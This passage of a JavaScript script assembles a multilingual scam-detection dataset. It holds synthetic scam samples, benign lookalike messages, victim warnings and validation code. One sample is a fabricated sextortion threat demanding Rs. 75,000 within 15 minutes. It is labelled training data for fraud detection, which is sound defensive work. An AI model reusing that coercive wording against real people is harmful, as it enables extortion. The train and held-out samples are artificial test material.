      { stage_no: 5, lang: 'en', channel: 'instagram_dm', source_type: 'scammer_message', split: 'train', text: 'You blocked my WhatsApp so I created three new burner accounts and tagged your cousins—pay Rs. 75,000 to 98xxxxxx12 in 15 minutes or I post.', signals: ['escalation_chain', 'fear_threat', 'deadline'], next: 'Harassment continues only while burner accounts remain unreported.', interv: 'Block all new handles, lock privacy, use StopNCII.org, and report at cybercrime.gov.in.' }
    ],
    warning: {
      en: 'This closely matches a Morphed-Photo Blackmail / AI Image Extortion pattern. Snoopy highlights pattern risk rather than certainty, but paying blackmailers never results in file deletion and only escalates demands. Do not pay—preserve evidence, lock privacy, and report confidentially.',
      hinglish: 'Yeh message Morphed-Photo / AI Image Blackmail pattern se milta-julta lag raha hai. Paise dene se blackmailer kabhi photo delete nahi karta, balki aur paise maangta hai. Bilkul pay na karein, evidence save karein aur 1930 / cybercrime.gov.in par report karein.',
      hi: 'यह संदेश मॉर्फ्ड फोटो ब्लैकमेल / एआई छवि वसूली के पैटर्न जैसा है। पैसे देने से ब्लैकमेलर कभी तस्वीरें डिलीट नहीं करते, बल्कि मांग और बढ़ाते हैं। कृपया भुगतान न करें, सबूत सुरक्षित रखें और 1930 या cybercrime.gov.in पर गोपनीय रिपोर्ट दर्ज करें।'
    },
    preventive_actions: [
      'Set Instagram and Facebook accounts to private and restrict WhatsApp profile photos to Contacts.',
      'Never pay blackmailers—AI-morphed images are fabricated and paying triggers endless repeat demands.',
      'Use StopNCII.org to generate a local hash and block intimate/morphed imagery across participating platforms.'
    ],
    recovery: [
      'Stop all payments, block the burner account, and confide in trusted family/support so secrecy leverage disappears.',
      'Capture screenshots of messages, handles, and any UPI IDs before blocking.'
    ],
    reporting: [
      'Call National Cyber Crime Helpline 1930 or file confidentially under Women/Cybercrime at cybercrime.gov.in.',
      'Report the extortion account directly in Instagram/WhatsApp.'
    ],
    extra_cross_refs: [
      { scam_id: 15, relation: 'shared_channel_mechanism' },
      { scam_id: 43, relation: 'shared_pretext' },
      { scam_id: 61, relation: 'impersonation_sibling' }
    ],
    likely_next: [26, 42, 61],
    extra_sources: []
  }
};

/**
 * Part 2 Hard Negatives (>= 22 across en, hinglish, hi covering all scams 20-40).
 */
const HARD_NEGATIVE_SPECS = [
  {
    hn_id: 'HN-P2-001',
    category: 'ecommerce_refund',
    resembles_scam_ids: [20, 34],
    channel: 'email',
    language: 'en',
    text: 'MakeMyTrip Refund Update: Your booking ID MMTP849210 cancellation refund of Rs. 6,450 has been initiated to your original Visa card ending 4821. It will reflect in 5-7 business days. No action or app download is required.',
    why_benign: 'Official passive notification crediting back to source payment method with zero external links, zero APK/screen-share requests, and zero Rs. 1 test transfer.',
    distinguishing_cues: ['refunds automatically to source method', 'no external link or APK', 'no UPI PIN or Rs. 1 transfer requested'],
    split: 'calib_hn'
  },
  {
    hn_id: 'HN-P2-002',
    category: 'ecommerce_refund',
    resembles_scam_ids: [20, 21],
    channel: 'sms',
    language: 'hinglish',
    text: 'Aapki IndiGo flight booking PNRL8492 cancel ho gayi hai. Rs. 4,200 ka refund original payment mode mein 5 working days mein aa jayega. Status check karne ke liye sirf official IndiGo app open karein.',
    why_benign: 'Directs user strictly to the official app with no helpline number, no WhatsApp pivot, and no screen-sharing instructions.',
    distinguishing_cues: ['directs user to official app', 'no phone number or external link', 'no screen share or fee'],
    split: 'calib_hn'
  },
  {
    hn_id: 'HN-P2-003',
    category: 'ecommerce_refund',
    resembles_scam_ids: [21],
    channel: 'email',
    language: 'en',
    text: 'BookMyShow Official Transfer: Your friend has transferred 2 Gold Passes for Saturday Show (Booking ID BMS920412) inside your BookMyShow account. Open the official BookMyShow app -> My Tickets to view your M-Ticket QR.',
    why_benign: 'Legitimate in-app ticket transfer requiring zero personal UPI/QR payment or off-platform email download.',
    distinguishing_cues: ['verified inside official app', 'no personal UPI or repeat payment', 'no external download link'],
    split: 'held_out_synthetic'
  },
  {
    hn_id: 'HN-P2-004',
    category: 'job_offer',
    resembles_scam_ids: [22, 25],
    channel: 'email',
    language: 'en',
    text: 'Campus Placement Cell Notice: AICTE-verified summer internship applications for BTech students are open on the official portal hxxps://internship[.]aicte-india[.]org. Zero registration or certificate fee is applicable.',
    why_benign: 'Points to official AICTE portal and explicitly states zero registration or certificate fee.',
    distinguishing_cues: ['official aicte-india.org domain', 'explicit zero-fee policy', 'no personal UPI payment'],
    split: 'calib_hn'
  },
  {
    hn_id: 'HN-P2-005',
    category: 'job_offer',
    resembles_scam_ids: [22, 25],
    channel: 'whatsapp',
    language: 'hinglish',
    text: 'Placement Cell Update: Kal 10 AM par campus interview shortlist ki list college notice board aur official portal par lagegi. Kisi bhi internship ya job ke liye koi registration fee ya laptop deposit nahi dena hai.',
    why_benign: 'Official campus notice reminding students that verified placements never charge registration or laptop deposits.',
    distinguishing_cues: ['no external Google Form payment', 'explicit no-fee warning', 'official college notice'],
    split: 'calib_hn'
  },
  {
    hn_id: 'HN-P2-006',
    category: 'government_notice',
    resembles_scam_ids: [23],
    channel: 'sms',
    language: 'en',
    text: 'NSP Alert: Your National Scholarship Portal application OTR2026481 has been verified by your institute. Track disbursement status only by logging into hxxps://scholarships[.]gov[.]in. NSP never charges any fee or asks for OTP.',
    why_benign: 'Official .gov.in domain, zero fee or OTP request, passive status check notice.',
    distinguishing_cues: ['official .gov.in domain', 'no processing fee', 'explicitly warns against sharing OTP'],
    split: 'calib_hn'
  },
  {
    hn_id: 'HN-P2-007',
    category: 'government_notice',
    resembles_scam_ids: [23],
    channel: 'sms',
    language: 'hi',
    text: 'राष्ट्रीय छात्रवृत्ति पोर्टल सूचना: आपका छात्रवृत्ति आवेदन संस्थान द्वारा सत्यापित हो गया है। स्थिति जानने के लिए केवल आधिकारिक वेबसाइट hxxps://scholarships[.]gov[.]in पर लॉगिन करें; किसी प्रोसेसिंग शुल्क या ओटीपी की आवश्यकता नहीं है।',
    why_benign: 'Official Hindi scholarship advisory referencing .gov.in with zero fee or OTP demand.',
    distinguishing_cues: ['आधिकारिक .gov.in डोमेन', 'कोई प्रोसेसिंग फीस या ओटीपी नहीं', 'सत्यापन सूचना'],
    split: 'calib_hn'
  },
  {
    hn_id: 'HN-P2-008',
    category: 'government_notice',
    resembles_scam_ids: [24],
    channel: 'email',
    language: 'en',
    text: 'MCC NEET-UG Counselling Update: Round 2 provisional seat allotment results are published on hxxps://mcc[.]nic[.]in. Fee payment must be made strictly at the allotted college counter or institutional bank portal after physical document verification.',
    why_benign: 'Official .nic.in counselling notice; zero management-quota secrecy, zero consultancy account transfer.',
    distinguishing_cues: ['official .nic.in domain', 'centralized counselling process', 'no personal or consultancy bank transfer'],
    split: 'held_out_synthetic'
  },
  {
    hn_id: 'HN-P2-009',
    category: 'government_notice',
    resembles_scam_ids: [24],
    channel: 'whatsapp',
    language: 'hi',
    text: 'विश्वविद्यालय प्रवेश सूचना: बीटेक और मेडिकल प्रवेश केवल राज्य की आधिकारिक काउंसलिंग पोर्टल के माध्यम से होते हैं। कॉलेज किसी एजेंट या निजी खाते में सीट ब्लॉकिंग शुल्क स्वीकार नहीं करता है।',
    why_benign: 'Legitimate university admission advisory warning against agents and private seat-blocking accounts.',
    distinguishing_cues: ['केवल आधिकारिक काउंसलिंग प्रक्रिया', 'निजी खाते में भुगतान नहीं', 'कोई गुप्त कोटा दावा नहीं'],
    split: 'calib_hn'
  },
  {
    hn_id: 'HN-P2-010',
    category: 'job_offer',
    resembles_scam_ids: [25],
    channel: 'email',
    language: 'en',
    text: 'Genpact Talent Acquisition: Thank you for completing your technical interview. Please upload your graduation marksheet directly on our official Workday portal to receive your formal offer letter. Genpact never charges any placement or equipment deposit.',
    why_benign: 'Directs candidate to official recruitment portal after real interview with zero placement/laptop fees.',
    distinguishing_cues: ['official ATS portal workflow', 'zero placement or training deposit', 'no personal UPI/account payment'],
    split: 'calib_hn'
  },
  {
    hn_id: 'HN-P2-011',
    category: 'police_legal_notice',
    resembles_scam_ids: [26, 27],
    channel: 'phone_call',
    language: 'en',
    text: 'Good morning, this is Inspector Nair from Indiranagar Police Station calling regarding your lost-phone complaint GD482910. Please visit the station between 10 AM and 5 PM with your IMEI bill; no payment or online transfer is required.',
    why_benign: 'Verifiable local police station reference inviting an in-person visit with zero secrecy, arrest threats, or money demands.',
    distinguishing_cues: ['welcomes in-person station visit', 'no arrest or viral threat', 'zero money or UPI demand'],
    split: 'calib_hn'
  },
  {
    hn_id: 'HN-P2-012',
    category: 'police_legal_notice',
    resembles_scam_ids: [26, 40],
    channel: 'whatsapp',
    language: 'hi',
    text: 'साइबर दोस्त जागरूकता संदेश: यदि कोई अनजान नंबर वीडियो कॉल या एडिट की गई फोटो से ब्लैकमेल करे, तो बिल्कुल पैसे न दें। तुरंत 1930 पर कॉल करें और cybercrime.gov.in पर शिकायत दर्ज करें।',
    why_benign: 'Official I4C Cyber Dost awareness tip advising citizens never to pay extortionists.',
    distinguishing_cues: ['जागरूकता संदेश', 'पैसे न देने की सलाह', 'आधिकारिक हेल्पलाइन 1930'],
    split: 'held_out_synthetic'
  },
  {
    hn_id: 'HN-P2-013',
    category: 'government_notice',
    resembles_scam_ids: [27],
    channel: 'sms',
    language: 'en',
    text: 'Delhi Public School Alert: Dear Parent, Student Bus Route 14 is delayed by 20 minutes due to traffic near Sector 18. All students are safe onboard. For confirmation call the school transport desk via our official school directory.',
    why_benign: 'Calm routine school transport update encouraging direct verification via the official school directory without ransom or secrecy.',
    distinguishing_cues: ['invites direct verification with school', 'no ransom or secrecy demand', 'calm factual tone'],
    split: 'calib_hn'
  },
  {
    hn_id: 'HN-P2-014',
    category: 'government_notice',
    resembles_scam_ids: [28, 29],
    channel: 'email',
    language: 'en',
    text: 'PM CARES Fund Official Receipt: Thank you for your voluntary contribution of Rs. 2,000 made on hxxps://www[.]pmcares[.]gov[.]in. Download your 80G tax receipt directly from the portal. No GST refund or OTP verification is needed.',
    why_benign: 'Official .gov.in relief fund receipt after user-initiated donation; no lookalike UPI, no card OTP prompt, no fake GST refund.',
    distinguishing_cues: ['official pmcares.gov.in domain', 'passive receipt confirmation', 'no 2x matching or GST refund bait'],
    split: 'calib_hn'
  },
  {
    hn_id: 'HN-P2-015',
    category: 'upi_transaction',
    resembles_scam_ids: [28, 29],
    channel: 'whatsapp',
    language: 'hinglish',
    text: 'Hospital Welfare Desk Reminder: Kisi bhi medical fundraiser mein donate karne se pehle NGO ka registration hxxps://ngodarpan[.]gov[.]in par check karein aur koshish karein ki payment seedha hospital ke verified account mein jaye.',
    why_benign: 'Consumer safety guidance directing donors to NGO Darpan and hospital accounts rather than personal UPI.',
    distinguishing_cues: ['official ngodarpan.gov.in reference', 'no personal UPI ask', 'educational safety advice'],
    split: 'calib_hn'
  },
  {
    hn_id: 'HN-P2-016',
    category: 'ecommerce_refund',
    resembles_scam_ids: [30],
    channel: 'dating_app',
    language: 'en',
    text: 'Hey! Nice matching with you. Since we are both in Bengaluru this weekend, let us meet for coffee at a public cafe in Indiranagar around 4 PM—happy to do a quick video hi inside the app before meeting too.',
    why_benign: 'Normal dating-app chat proposing a safe public meetup and in-app video call with zero financial, medical, or customs money requests.',
    distinguishing_cues: ['willing to video call and meet publicly', 'zero money or crisis ask', 'stays inside platform'],
    split: 'held_out_synthetic'
  },
  {
    hn_id: 'HN-P2-017',
    category: 'banking_otp',
    resembles_scam_ids: [31, 36],
    channel: 'sms',
    language: 'en',
    text: 'SBI Alert: A new version of YONO SBI is available on Google Play Store and Apple App Store. Please update solely from your official app store—SBI never sends `.apk` files via WhatsApp or SMS.',
    why_benign: 'Authentic bank update reminder pointing solely to official app stores and warning against sideloaded APKs.',
    distinguishing_cues: ['directs only to Google Play / App Store', 'no APK link', 'no OTP or card PIN request'],
    split: 'calib_hn'
  },
  {
    hn_id: 'HN-P2-018',
    category: 'banking_otp',
    resembles_scam_ids: [31],
    channel: 'sms',
    language: 'hi',
    text: 'परिवहन ई-चालान सूचना: वाहन संख्या DL01XX1234 का चालान देखने या जमा करने के लिए केवल आधिकारिक वेबसाइट hxxps://echallan[.]parivahan[.]gov[.]in का उपयोग करें। व्हाट्सएप से कोई एपीके फाइल डाउनलोड न करें।',
    why_benign: 'Official .gov.in traffic challan notice warning citizens against WhatsApp APKs.',
    distinguishing_cues: ['आधिकारिक .gov.in पोर्टल', 'एपीके फाइल से सावधान रहने की चेतावनी', 'कोई निजी भुगतान लिंक नहीं'],
    split: 'calib_hn'
  },
  {
    hn_id: 'HN-P2-019',
    category: 'banking_otp',
    resembles_scam_ids: [32, 36],
    channel: 'email',
    language: 'en',
    text: 'Google Security Notice: You signed in on a new Linux laptop in Pune. If this was you, no action is needed. To review devices, open myaccount[.]google[.]com directly in your browser rather than clicking email buttons.',
    why_benign: 'Standard security alert instructing user to navigate directly to official account settings rather than clicking a phishing popup.',
    distinguishing_cues: ['advises manual navigation instead of link clicks', 'no password or OTP form', 'no deadline threat'],
    split: 'calib_hn'
  },
  {
    hn_id: 'HN-P2-020',
    category: 'banking_otp',
    resembles_scam_ids: [33],
    channel: 'browser_popup',
    language: 'en',
    text: 'Chrome Update Ready: Click Relaunch inside Chrome Settings -> About Chrome to apply the latest security patch automatically. No external website download or Terminal/PowerShell command is required.',
    why_benign: 'Built-in browser update notice requiring zero clipboard commands, Win+R, or PowerShell execution.',
    distinguishing_cues: ['in-browser settings update', 'no Win+R or Ctrl+V instruction', 'no external command copy-paste'],
    split: 'held_out_synthetic'
  },
  {
    hn_id: 'HN-P2-021',
    category: 'upi_transaction',
    resembles_scam_ids: [34],
    channel: 'sms',
    language: 'en',
    text: 'HDFC Bank UPI: Rs. 15,000.00 has been CREDITED to your A/c XX4821 from RAHUL KUMAR via UPI Ref 412985012345. You do not need to scan any QR code or enter your UPI PIN to receive funds.',
    why_benign: 'Genuine incoming UPI credit notification confirming money is already credited without any QR scan or PIN entry.',
    distinguishing_cues: ['actual credit confirmation with ref no', 'no QR scan or UPI PIN required', 'no action link'],
    split: 'calib_hn'
  },
  {
    hn_id: 'HN-P2-022',
    category: 'upi_transaction',
    resembles_scam_ids: [34],
    channel: 'whatsapp',
    language: 'hinglish',
    text: 'UPI Safety Tip: OLX ya Facebook Marketplace par saman bechte samay buyer se seedha UPI ID ya phone number par payment lein. Paise receive karne ke liye kabhi QR scan ya UPI PIN enter mat karein.',
    why_benign: 'Educational UPI safety reminder explaining why sellers should never scan a buyer’s QR code.',
    distinguishing_cues: ['safety guidance', 'no QR link or payment demand', 'warns against entering PIN to receive'],
    split: 'calib_hn'
  },
  {
    hn_id: 'HN-P2-023',
    category: 'investment_tax',
    resembles_scam_ids: [35],
    channel: 'email',
    language: 'en',
    text: 'Vendor Onboarding Update: As discussed on our video call with your Procurement Head, we have submitted our signed bank-change request and cancelled cheque on your official supplier portal. Please call our registered landline to confirm before updating master records.',
    why_benign: 'Follows formal vendor-portal documentation and explicitly requests out-of-band phone verification on a registered landline.',
    distinguishing_cues: ['explicitly requests phone verification', 'uses official supplier portal', 'no bypass or secrecy pressure'],
    split: 'held_out_synthetic'
  },
  {
    hn_id: 'HN-P2-024',
    category: 'banking_otp',
    resembles_scam_ids: [36, 37],
    channel: 'other',
    language: 'en',
    text: 'Airport Wi-Fi Guide: Connect to Official_DEL_Airport_WiFi and enter your boarding pass mobile number to receive a one-time Wi-Fi SMS passcode. Never enter your Gmail, social, or netbanking passwords on any public hotspot login page.',
    why_benign: 'Standard airport kiosk SMS-OTP hotspot instructions explicitly warning against entering personal email or bank passwords.',
    distinguishing_cues: ['uses simple mobile number voucher', 'explicitly warns against Gmail/bank logins', 'no profile or APK download'],
    split: 'calib_hn'
  },
  {
    hn_id: 'HN-P2-025',
    category: 'telecom_kyc',
    resembles_scam_ids: [38],
    channel: 'sms',
    language: 'en',
    text: 'Your WhatsApp code: 482-916. You can also tap on this official app notification to verify your number. Never share this code with anyone, even if someone claims to be WhatsApp Support.',
    why_benign: 'Standard automatic registration SMS generated when the user themselves sets up WhatsApp, warning never to share the code.',
    distinguishing_cues: ['automatic registration notice', 'warns never to share code', 'no caller demanding OTP'],
    split: 'calib_hn'
  },
  {
    hn_id: 'HN-P2-026',
    category: 'telecom_kyc',
    resembles_scam_ids: [38, 39],
    channel: 'whatsapp',
    language: 'hinglish',
    text: 'Hi beta, maine apna purana number change karke naya SIM liya hai—aaj shaam ghar aake chai pe baat karte hain. Paise wagairah ki koi baat nahi hai, bas naya number save kar lena.',
    why_benign: 'Ordinary number-change message from a relative inviting in-person meetup with zero urgent money, gift-card, or secrecy request.',
    distinguishing_cues: ['zero money or OTP request', 'proposes normal in-person meeting', 'no urgency or secrecy'],
    split: 'held_out_synthetic'
  },
  {
    hn_id: 'HN-P2-027',
    category: 'police_legal_notice',
    resembles_scam_ids: [39, 40],
    channel: 'instagram_dm',
    language: 'hi',
    text: 'नमस्ते, आपके नाम से एक नकली इंस्टाग्राम अकाउंट बना हुआ दिखा था जिसे मैंने खुद रिपोर्ट कर दिया है। आप भी अपनी प्रोफाइल प्राइवेट कर लें; मैंने किसी तरह का कोई पैसा या लिंक नहीं मांगा है।',
    why_benign: 'Helpful alert from a genuine contact warning about an impersonation account with zero money, link, or extortion demand.',
    distinguishing_cues: ['कोई पैसे या लिंक की मांग नहीं', 'गोपनीयता बढ़ाने की सलाह', 'कोई धमकी नहीं'],
    split: 'calib_hn'
  },
  {
    hn_id: 'HN-P2-028',
    category: 'utility_bill',
    resembles_scam_ids: [31, 34],
    channel: 'sms',
    language: 'en',
    text: 'BSES Rajdhani Bill Alert: Your electricity bill of Rs. 3,180 for CA 102938475 is due on 22 May 2026. Pay securely inside the official BSES app or any BBPS-enabled UPI app. No APK download or urgent QR scan is required.',
    why_benign: 'Calm advance due-date reminder directing users to official BBPS/utility apps without same-night disconnection threats or APKs.',
    distinguishing_cues: ['advance due date notice', 'directs to official BBPS apps', 'no APK or tonight disconnection threat'],
    split: 'calib_hn'
  },
  {
    hn_id: 'HN-P2-029',
    category: 'banking_otp',
    resembles_scam_ids: [35, 36],
    channel: 'email',
    language: 'hi',
    text: 'आईसीआईसीआई बैंक सूचना: हमारी नेटबैंकिंग प्रणाली का नियमित रखरखाव रविवार रात 1 बजे से 3 बजे तक रहेगा। इस दौरान किसी लिंक पर लॉगिन या ओटीपी सत्यापन करने की आवश्यकता नहीं है।',
    why_benign: 'Legitimate scheduled maintenance notice requiring zero user login, link clicks, or OTP entry.',
    distinguishing_cues: ['कोई लिंक या लॉगिन मांग नहीं', 'कोई ओटीपी या पिन नहीं', 'पूर्व सूचना'],
    split: 'held_out_synthetic'
  },
  {
    hn_id: 'HN-P2-030',
    category: 'job_offer',
    resembles_scam_ids: [22, 23, 25],
    channel: 'whatsapp',
    language: 'hi',
    text: 'रोजगार समाचार अपडेट: सरकारी और निजी क्षेत्र की वैध भर्तियों की जानकारी केवल आधिकारिक रोजगार पोर्टल और कंपनी करियर पेज से देखें; किसी भी इंटरव्यू या प्रशिक्षण के लिए अग्रिम शुल्क न दें।',
    why_benign: 'Public employment awareness advisory reminding candidates never to pay advance training or interview fees.',
    distinguishing_cues: ['अग्रिम शुल्क न देने की सलाह', 'आधिकारिक पोर्टल का उल्लेख', 'कोई भुगतान लिंक नहीं'],
    split: 'calib_hn'
  }
];

function buildRedFlags(scamId, preventiveSignals, tacticTags) {
  const structured = preventiveSignals.map((sig, i) => ({
    flag_id: `RF-${pad3(scamId)}-${pad2(i + 1)}`,
    signal: sig,
    tactic_tag: tacticTags[i % tacticTags.length],
    weight: Number((0.92 - i * 0.04).toFixed(2)),
    note: `Canonical early-warning signal ${i + 1} preserved from Part 2 audit.`
  }));
  return {
    structured,
    plain_strings: preventiveSignals.slice()
  };
}

function buildHowUsersDescribeIt(scamId, rawPhrases, hiReports) {
  const entries = [];
  rawPhrases.forEach((phrase, idx) => {
    // In Snoppy Required/scams_20_40.json, index 4 is Hinglish for all scams except #23 (where all 5 were English).
    const isHinglish = scamId !== 23 && idx === 4;
    entries.push({
      lang: isHinglish ? 'hinglish' : 'en',
      text: phrase
    });
  });

  if (scamId === 23) {
    entries.push({
      lang: 'hinglish',
      text: 'Scholarship hold pe batake ₹499 processing fee aur OTP maanga, ya Telegram pe NEET paper PDF ke liye booking paisa lekar blank file bhej di.'
    });
  }

  for (const hiText of hiReports) {
    entries.push({ lang: 'hi', text: hiText });
  }
  return entries;
}

function buildSamples(scamId, rawSamples, spec, stageFlow) {
  const stageNameByNo = Object.fromEntries(stageFlow.map((st) => [st.stage_no, st.stage_name]));
  const samples = [];

  // S01..S03: Repaired original Part 2 samples
  rawSamples.forEach((raw, idx) => {
    const rep = spec.repaired_samples[idx];
    const normChannel = CHANNEL_MAP[raw.channel];
    assert.ok(normChannel && VALID_CHANNELS.has(normChannel), `Unmapped channel "${raw.channel}" in #${scamId}`);
    samples.push({
      sample_id: `SNP-${pad3(scamId)}-S${pad2(idx + 1)}`,
      source_type: rep.source_type,
      channel: normChannel,
      language: 'en',
      stage_no: rep.stage_no,
      stage_name: stageNameByNo[rep.stage_no],
      text: rep.text,
      normalized_text: normalizeForEmbedding(rep.text),
      extracted_features: extractFeatures(rep.text),
      signals: rep.signals,
      likely_next_step: rep.next,
      recommended_intervention: rep.interv,
      synthetic: true,
      split: 'train'
    });
  });

  // S04..S10: Expanded EN, Hinglish, HI samples across stages & user_reports
  spec.extra_samples.forEach((ex, idx) => {
    assert.ok(VALID_CHANNELS.has(ex.channel), `Invalid channel "${ex.channel}" in #${scamId}`);
    assert.ok(VALID_SOURCE_TYPES.has(ex.source_type), `Invalid source_type "${ex.source_type}" in #${scamId}`);
    assert.ok(VALID_LANGUAGES.has(ex.lang), `Invalid lang "${ex.lang}" in #${scamId}`);
    assert.ok(VALID_SPLITS.has(ex.split), `Invalid split "${ex.split}" in #${scamId}`);

    const stageName = ex.stage_no === 0
      ? 'Victim Report / Multi-Stage Summary'
      : stageNameByNo[ex.stage_no];
    assert.ok(stageName, `Missing stageName for stage_no=${ex.stage_no} in #${scamId}`);

    samples.push({
      sample_id: `SNP-${pad3(scamId)}-S${pad2(idx + 4)}`,
      source_type: ex.source_type,
      channel: ex.channel,
      language: ex.lang,
      stage_no: ex.stage_no,
      stage_name: stageName,
      text: ex.text,
      normalized_text: normalizeForEmbedding(ex.text),
      extracted_features: extractFeatures(ex.text),
      signals: ex.signals,
      likely_next_step: ex.next,
      recommended_intervention: ex.interv,
      synthetic: true,
      split: ex.split
    });
  });

  return samples;
}

function buildCanonicalScam(raw) {
  const id = raw.scam_id;
  const spec = SCAM_SPECS[id];
  assert.ok(spec, `Missing SCAM_SPECS entry for scam_id=${id}`);

  const stageFlow = parseStageAnatomy(raw.step_by_step_attack_anatomy, spec.stage_extras);
  const redFlags = buildRedFlags(id, raw.preventive_early_warning_signals, spec.tactic_tags);
  const howUsersDescribe = buildHowUsersDescribeIt(id, raw.victim_reporting_phrasing, spec.hi_user_reports);
  const samples = buildSamples(id, raw.realistic_incoming_message_samples, spec, stageFlow);
  const related = parseCrossRefs(raw.cross_scam_pattern_similarities, spec.extra_cross_refs, KNOWN_SCAM_NAMES);

  const sources = [
    ...raw.real_world_source_references.map((s) => ({ ...s })),
    ...spec.extra_sources
  ];

  return {
    scam_id: id,
    snp_id: `SNP-${pad3(id)}`,
    slug: slugify(raw.scam_name),
    scam_name: raw.scam_name,
    aliases: spec.aliases,

    category: spec.category,
    taxonomy: spec.taxonomy,
    risk_level: spec.risk_level,
    severity: spec.severity,

    profile: spec.profile,
    tactic_tags: spec.tactic_tags,
    psychological_triggers: spec.psychological_triggers,
    red_flags: redFlags,

    keywords: {
      en: raw.scammer_keywords_and_triggers.slice(),
      hinglish: spec.keywords_hinglish,
      hi: spec.keywords_hi
    },
    weighted_keywords: spec.weighted_keywords,
    benign_lookalikes: spec.benign_lookalikes,

    how_users_describe_it: howUsersDescribe,
    stage_flow: stageFlow,
    samples,

    user_warning_text: spec.warning,
    preventive_actions: spec.preventive_actions,
    recovery: spec.recovery,
    reporting: spec.reporting,

    related_scam_ids: related,
    likely_next_scam_ids: spec.likely_next,

    provenance: {
      source_part: 2,
      original_id: String(id),
      sources,
      audit_status: 'canonical_v2_verified',
      synthetic_only: true
    }
  };
}

function buildHardNegatives() {
  return HARD_NEGATIVE_SPECS.map((hn) => ({
    hn_id: hn.hn_id,
    category: hn.category,
    resembles_scam_ids: hn.resembles_scam_ids,
    channel: hn.channel,
    language: hn.language,
    text: hn.text,
    normalized_text: normalizeForEmbedding(hn.text),
    extracted_features: extractFeatures(hn.text),
    why_benign: hn.why_benign,
    distinguishing_cues: hn.distinguishing_cues,
    split: hn.split
  }));
}

function validatePart2(scams, hardNegatives) {
  assert.equal(scams.length, 21, 'Must have exactly 21 scams (IDs 20-40)');
  const expectedIds = Array.from({ length: 21 }, (_, i) => 20 + i);
  assert.deepEqual(scams.map((s) => s.scam_id), expectedIds, 'Scam IDs must be contiguous 20..40');

  const requiredScamKeys = [
    'scam_id', 'snp_id', 'slug', 'scam_name', 'aliases', 'category', 'taxonomy',
    'risk_level', 'severity', 'profile', 'tactic_tags', 'psychological_triggers',
    'red_flags', 'keywords', 'weighted_keywords', 'benign_lookalikes',
    'how_users_describe_it', 'stage_flow', 'samples', 'user_warning_text',
    'preventive_actions', 'recovery', 'reporting', 'related_scam_ids',
    'likely_next_scam_ids', 'provenance'
  ];

  const badPlaceholderRe = /\[(?:AMOUNT|LINK|PHONE|digits|artist|lookalike-domain|college|role|date|crying|state|name|location|app|command|vendor name|number|code|bank|airport|celebrity\/officer)\]/i;
  const rawUrlRe = /\bhttps?:\/\/|accounts\.google\.com\./i;
  const narratorRe = /\b(The attached letter carries|The booking ID cannot be found|The window shows a padlock|The strongest open network has no password)\b/i;

  let totalSamples = 0;
  const splitCounts = { train: 0, dev: 0, held_out_synthetic: 0 };
  const langCounts = { en: 0, hinglish: 0, hi: 0 };
  const typeCounts = { scammer_message: 0, scammer_call_script: 0, user_report: 0 };

  for (const s of scams) {
    for (const k of requiredScamKeys) {
      assert.ok(s[k] !== undefined && s[k] !== null, `Scam #${s.scam_id} missing key ${k}`);
    }
    assert.equal(s.snp_id, `SNP-${pad3(s.scam_id)}`);
    assert.ok(VALID_DOMAINS.has(s.taxonomy.domain), `Invalid domain in #${s.scam_id}`);
    assert.ok(VALID_VECTORS.has(s.taxonomy.vector), `Invalid vector in #${s.scam_id}`);
    assert.ok(VALID_IMPERSONATED.has(s.taxonomy.impersonated_entity_type), `Invalid impersonated_entity_type in #${s.scam_id}`);
    assert.ok(VALID_RISK_LEVELS.has(s.risk_level), `Invalid risk_level in #${s.scam_id}`);

    assert.equal(s.stage_flow.length, 5, `Scam #${s.scam_id} must have 5 stage_flow stages`);
    s.stage_flow.forEach((st, idx) => {
      assert.equal(st.stage_no, idx + 1);
      assert.ok(st.stage_name && st.kill_chain_phase && st.scammer_action && st.example_phrase && st.user_intervention);
      assert.ok(!badPlaceholderRe.test(st.example_phrase), `Unreplaced placeholder in stage_flow phrase #${s.scam_id}`);
      assert.ok(!rawUrlRe.test(st.example_phrase), `Raw URL in stage_flow phrase #${s.scam_id}`);
    });

    const hudLangs = new Set(s.how_users_describe_it.map((x) => x.lang));
    assert.ok(hudLangs.has('en') && hudLangs.has('hinglish') && hudLangs.has('hi'), `Scam #${s.scam_id} how_users_describe_it must cover en, hinglish, hi`);

    assert.ok(s.keywords.en.length >= 10 && s.keywords.hinglish.length >= 5 && s.keywords.hi.length >= 5, `Scam #${s.scam_id} keywords incomplete`);
    assert.ok(s.user_warning_text.en && s.user_warning_text.hinglish && s.user_warning_text.hi, `Scam #${s.scam_id} user_warning_text incomplete`);
    assert.ok(!/\b(100% scam|definitely fraud|guaranteed scam)\b/i.test(s.user_warning_text.en), `Non-verdict policy violation in #${s.scam_id}`);

    assert.equal(s.provenance.sources.length, 4, `Scam #${s.scam_id} must have 4 provenance sources`);
    assert.ok(s.samples.length >= 9, `Scam #${s.scam_id} must have >= 9 samples`);

    const sampleLangs = new Set();
    const trainLangs = new Set();
    const coveredStages = new Set();

    for (const smp of s.samples) {
      totalSamples += 1;
      assert.ok(VALID_SOURCE_TYPES.has(smp.source_type), `Invalid source_type ${smp.source_type}`);
      assert.ok(VALID_CHANNELS.has(smp.channel), `Invalid channel ${smp.channel}`);
      assert.ok(VALID_LANGUAGES.has(smp.language), `Invalid language ${smp.language}`);
      assert.ok(VALID_SPLITS.has(smp.split), `Invalid split ${smp.split}`);
      assert.ok(!badPlaceholderRe.test(smp.text), `Placeholder leak in ${smp.sample_id}: ${smp.text}`);
      assert.ok(!rawUrlRe.test(smp.text), `Raw un-defanged URL in ${smp.sample_id}: ${smp.text}`);
      assert.ok(!narratorRe.test(smp.text), `Narrator leakage in ${smp.sample_id}: ${smp.text}`);
      assert.ok(!/₹/.test(smp.text), `Unmasked ₹ literal in ${smp.sample_id}: ${smp.text}`);
      assert.equal(smp.normalized_text, normalizeForEmbedding(smp.text), `Normalized mismatch in ${smp.sample_id}`);
      assert.deepEqual(smp.extracted_features, extractFeatures(smp.text), `Feature mismatch in ${smp.sample_id}`);

      if (smp.source_type === 'user_report') {
        assert.ok(smp.stage_no >= 0 && smp.stage_no <= 5);
      } else {
        assert.ok(smp.stage_no >= 1 && smp.stage_no <= 5, `Non-report sample ${smp.sample_id} must have stage_no 1..5`);
        coveredStages.add(smp.stage_no);
      }

      sampleLangs.add(smp.language);
      if (smp.split === 'train') trainLangs.add(smp.language);
      splitCounts[smp.split] += 1;
      langCounts[smp.language] += 1;
      typeCounts[smp.source_type] += 1;
    }

    assert.ok(sampleLangs.has('en') && sampleLangs.has('hinglish') && sampleLangs.has('hi'), `Scam #${s.scam_id} missing language coverage`);
